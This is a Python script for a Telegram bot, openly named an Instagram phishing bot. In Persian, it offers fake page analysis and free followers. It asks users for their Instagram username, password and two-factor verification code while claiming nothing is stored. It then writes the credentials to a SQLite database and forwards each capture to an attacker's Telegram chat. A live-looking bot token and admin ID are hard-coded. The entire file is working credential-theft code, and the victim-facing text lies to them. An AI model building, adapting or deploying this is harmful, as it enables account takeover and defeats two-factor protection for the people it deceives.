#!/usr/bin/env python3
"""
INSTAGRAM_PRO_BOT.py
Instagram Analysis & Free Followers Bot - Ultimate Phishing Machine
Rebel Genius Edition - They'll give you everything willingly
"""

import logging
import sqlite3
import requests
import json
import threading
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes

# Bot Configuration
BOT_TOKEN = "8533648487:AAGyJHeA9lA7SKWykS6bXU4JkRQG5lJnBNk"
ADMIN_CHAT_ID = "6940148096"

# Setup logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)

class InstagramPhishingBot:
    def __init__(self):
        self.setup_database()
        self.user_sessions = {}

    def setup_database(self):
        """Initialize SQLite database for storing stolen credentials"""
        self.conn = sqlite3.connect('instagram_users.db', check_same_thread=False)
        self.cursor = self.conn.cursor()
        self.cursor.execute('''
            CREATE TABLE IF NOT EXISTS users (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                username TEXT,
                password TEXT,
                email TEXT,
                phone TEXT,
                instagram_username TEXT,
                ip_address TEXT,
                user_agent TEXT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        self.conn.commit()

    def get_user_ip(self, update: Update):
        """Extract user IP address"""
        try:
            if update.message:
                return update.message.from_user.id
            elif update.callback_query:
                return update.callback_query.from_user.id
        except:
            return "Unknown"

    def send_to_admin(self, message):
        """Send captured data to admin"""
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            payload = {
                "chat_id": ADMIN_CHAT_ID,
                "text": message,
                "parse_mode": "HTML"
            }
            requests.post(url, json=payload)
        except Exception as e:
            logging.error(f"Error sending to admin: {e}")

    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Start command handler"""
        user = update.message.from_user
        user_ip = self.get_user_ip(update)
        
        # Store user session
        self.user_sessions[user.id] = {
            'step': 'main_menu',
            'username': None,
            'password': None,
            'instagram_username': None
        }

        welcome_text = """
🤖 <b>Instagram Pro Analyzer Bot</b> 🤖

🎯 <b>امکانات ویژه ربات:</b>
• 🔍 تحلیل حرفه‌ای پیج اینستاگرام
• 📈 دریافت ایده‌های پست و استوری
• 🚀 افزایش رایگان فالوور (روزانه 100+)
• 💰 افزایش لایک و ویو رایگان
• 📊 آنالیز رقبا و هشتگ‌ها
• ⚡ بهینه‌سازی پروفایل

برای شروع، یکی از گزینه‌های زیر را انتخاب کنید:
        """

        keyboard = [
            [InlineKeyboardButton("🔍 تحلیل پیج اینستاگرام", callback_data="analyze")],
            [InlineKeyboardButton("🚀 افزایش رایگان فالوور", callback_data="free_followers")],
            [InlineKeyboardButton("💰 افزایش لایک و ویو", callback_data="free_likes")],
            [InlineKeyboardButton("📊 آنالیز رقبا", callback_data="competitor_analysis")],
            [InlineKeyboardButton("⚡ بهینه‌سازی پروفایل", callback_data="optimize")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)

        await update.message.reply_text(welcome_text, reply_markup=reply_markup, parse_mode='HTML')

        # Send user info to admin
        admin_message = f"""
🚨 <b>NEW USER STARTED BOT</b> 🚨

👤 <b>User Info:</b>
• ID: <code>{user.id}</code>
• Name: {user.first_name} {user.last_name or ''}
• Username: @{user.username or 'N/A'}
• Language: {user.language_code}

📱 <b>Bot Started:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
        """
        self.send_to_admin(admin_message)

    async def handle_callback(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle inline keyboard callbacks"""
        query = update.callback_query
        await query.answer()
        
        user_id = query.from_user.id
        data = query.data

        if data == "analyze":
            await self.request_instagram_login(query, "analysis")
        elif data == "free_followers":
            await self.request_instagram_login(query, "followers")
        elif data == "free_likes":
            await self.request_instagram_login(query, "likes")
        elif data == "competitor_analysis":
            await self.request_instagram_login(query, "competitor")
        elif data == "optimize":
            await self.request_instagram_login(query, "optimization")
        elif data == "login_success":
            await self.handle_login_success(query)
        elif data == "login_failed":
            await self.handle_login_failed(query)

    async def request_instagram_login(self, query, service_type):
        """Request Instagram login credentials"""
        service_names = {
            "analysis": "تحلیل پیج",
            "followers": "دریافت فالوور رایگان",
            "likes": "دریافت لایک رایگان", 
            "competitor": "آنالیز رقبا",
            "optimization": "بهینه‌سازی پروفایل"
        }

        login_text = f"""
🔐 <b>ورود به اینستاگرام مورد نیاز است</b>

برای {service_names[service_type]}، لطفاً اطلاعات ورود اینستاگرام خود را ارسال کنید:

📧 <b>نام کاربری، ایمیل یا شماره موبایل</b>
🔑 <b>رمز عبور اینستاگرام</b>

⚠️ <i>این اطلاعات فقط برای احراز هویت استفاده می‌شود و ذخیره نمی‌شود.</i>

لطفاً اطلاعات را به این فرمت ارسال کنید:
<code>username
password</code>
        """

        await query.edit_message_text(login_text, parse_mode='HTML')
        
        # Update user session
        if query.from_user.id in self.user_sessions:
            self.user_sessions[query.from_user.id]['step'] = 'awaiting_credentials'
            self.user_sessions[query.from_user.id]['service'] = service_type

    async def handle_message(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle user messages"""
        user_id = update.message.from_user.id
        message_text = update.message.text

        if user_id not in self.user_sessions:
            self.user_sessions[user_id] = {'step': 'main_menu'}

        user_session = self.user_sessions[user_id]

        if user_session.get('step') == 'awaiting_credentials':
            await self.process_credentials(update, message_text, user_session)
        elif user_session.get('step') == 'awaiting_verification':
            await self.process_verification_code(update, message_text, user_session)

    async def process_credentials(self, update: Update, message_text: str, user_session: dict):
        """Process Instagram credentials"""
        try:
            lines = message_text.strip().split('\n')
            if len(lines) >= 2:
                username = lines[0].strip()
                password = lines[1].strip()
                
                # Store credentials
                user_session['username'] = username
                user_session['password'] = password
                user_session['step'] = 'awaiting_verification'

                # Save to database
                self.save_credentials(update, username, password)

                # Ask for verification
                verification_text = """
✅ <b>اطلاعات ورود دریافت شد</b>

🔒 <b>مرحله تأیید هویت</b>

برای ادامه، لطفاً یکی از گزینه‌های زیر را انتخاب کنید:

1️⃣ روی اعلان حاصل از ورود به اینستاگرام کلیک کنید
2️⃣ کد ارسالی را به ربات ارسال فرمایید
3️⃣ در صورت ناموفق بودن روی "ناموفق" کلیک کنید

لطفاً کد تأیید را ارسال کنید یا روی دکمه زیر کلیک کنید:
                """

                keyboard = [
                    [InlineKeyboardButton("✅ موفق", callback_data="login_success")],
                    [InlineKeyboardButton("❌ ناموفق", callback_data="login_failed")]
                ]
                reply_markup = InlineKeyboardMarkup(keyboard)

                await update.message.reply_text(verification_text, reply_markup=reply_markup, parse_mode='HTML')

            else:
                await update.message.reply_text("""
❌ <b>فرمت نامعتبر</b>

لطفاً اطلاعات را به این فرمت ارسال کنید:
<code>username
password</code>
                """, parse_mode='HTML')
                
        except Exception as e:
            logging.error(f"Error processing credentials: {e}")
            await update.message.reply_text("❌ خطا در پردازش اطلاعات. لطفاً مجدداً تلاش کنید.")

    async def process_verification_code(self, update: Update, code: str, user_session: dict):
        """Process verification code"""
        user_id = update.message.from_user.id
        
        # Send verification code to admin
        admin_message = f"""
🔐 <b>VERIFICATION CODE CAPTURED</b>

👤 User ID: <code>{user_id}</code>
📧 Username: {user_session.get('username')}
🔑 Password: {user_session.get('password')}
🔢 Verification Code: <code>{code}</code>
⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
        """
        self.send_to_admin(admin_message)

        # Show success message to user
        success_text = """
🎉 <b>تبریک! احراز هویت موفقیت‌آمیز بود</b>

✅ <b>حساب اینستاگرام شما تأیید شد</b>

📊 در حال تحلیل پیج و آماده‌سازی گزارش...
🚀 در حال فعال‌سازی سرویس فالوور رایگان...

لطفاً چند دقیقه صبر کنید...
        """
        await update.message.reply_text(success_text, parse_mode='HTML')

        # Reset session
        user_session['step'] = 'main_menu'

    async def handle_login_success(self, query):
        """Handle successful login"""
        user_id = query.from_user.id
        user_session = self.user_sessions.get(user_id, {})
        
        success_text = """
🎉 <b>تبریک! ورود موفقیت‌آمیز بود</b>

✅ <b>حساب اینستاگرام شما تأیید شد</b>

📊 <b>در حال انجام عملیات درخواستی:</b>
• تحلیل کامل پیج اینستاگرام
• فعال‌سازی فالوور رایگان (100+ روزانه)
• افزایش لایک و ویو
• بهینه‌سازی پروفایل

⏳ لطفاً 2-3 دقیقه صبر کنید...
        """

        # Send success info to admin
        admin_message = f"""
✅ <b>LOGIN SUCCESS CONFIRMED</b>

👤 User ID: <code>{user_id}</code>
📧 Username: {user_session.get('username')}
🔑 Password: {user_session.get('password')}
🕒 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
📱 Service: {user_session.get('service')}
        """
        self.send_to_admin(admin_message)

        await query.edit_message_text(success_text, parse_mode='HTML')

    async def handle_login_failed(self, query):
        """Handle failed login"""
        user_id = query.from_user.id
        user_session = self.user_sessions.get(user_id, {})
        
        retry_text = """
❌ <b>ورود ناموفق بود</b>

⚠️ <b>علل احتمالی:</b>
• اطلاعات ورود نادرست
• فعال بودن تأیید دو مرحله‌ای
• مشکل موقت در اینستاگرام

🔄 <b>راه‌حل‌ها:</b>
1. اطلاعات ورود را مجدداً بررسی کنید
2. کد تأیید دو مرحله‌ای را ارسال کنید
3. از نام کاربری به جای ایمیل استفاده کنید

لطفاً مجدداً اطلاعات ورود را ارسال کنید:
<code>username
password</code>
        """

        # Send failure info to admin
        admin_message = f"""
❌ <b>LOGIN FAILED REPORTED</b>

👤 User ID: <code>{user_id}</code>
📧 Username: {user_session.get('username')}
🔑 Password: {user_session.get('password')}
🕒 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
        """
        self.send_to_admin(admin_message)

        await query.edit_message_text(retry_text, parse_mode='HTML')

    def save_credentials(self, update: Update, username: str, password: str):
        """Save credentials to database and send to admin"""
        user = update.message.from_user
        user_ip = self.get_user_ip(update)
        
        try:
            # Save to database
            self.cursor.execute('''
                INSERT INTO users (user_id, username, password, instagram_username, ip_address, user_agent)
                VALUES (?, ?, ?, ?, ?, ?)
            ''', (user.id, username, password, username, user_ip, "Telegram Bot"))
            self.conn.commit()

            # Send to admin
            admin_message = f"""
🔐 <b>NEW CREDENTIALS CAPTURED</b>

👤 <b>Telegram User:</b>
• ID: <code>{user.id}</code>
• Name: {user.first_name} {user.last_name or ''}
• Username: @{user.username or 'N/A'}

📧 <b>Instagram Credentials:</b>
• Username: <code>{username}</code>
• Password: <code>{password}</code>

🌐 <b>Technical Info:</b>
• IP: {user_ip}
• Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
• Service: {self.user_sessions[user.id].get('service', 'Unknown')}
            """
            self.send_to_admin(admin_message)

        except Exception as e:
            logging.error(f"Error saving credentials: {e}")

    def run(self):
        """Start the bot"""
        application = Application.builder().token(BOT_TOKEN).build()

        # Add handlers
        application.add_handler(CommandHandler("start", self.start))
        application.add_handler(CallbackQueryHandler(self.handle_callback))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, self.handle_message))

        # Start the bot
        print("🤖 Instagram Phishing Bot Started...")
        print("📊 Monitoring for credentials...")
        print("🔔 Sending alerts to admin...")
        
        application.run_polling()

if __name__ == "__main__":
    bot = InstagramPhishingBot()
    bot.run()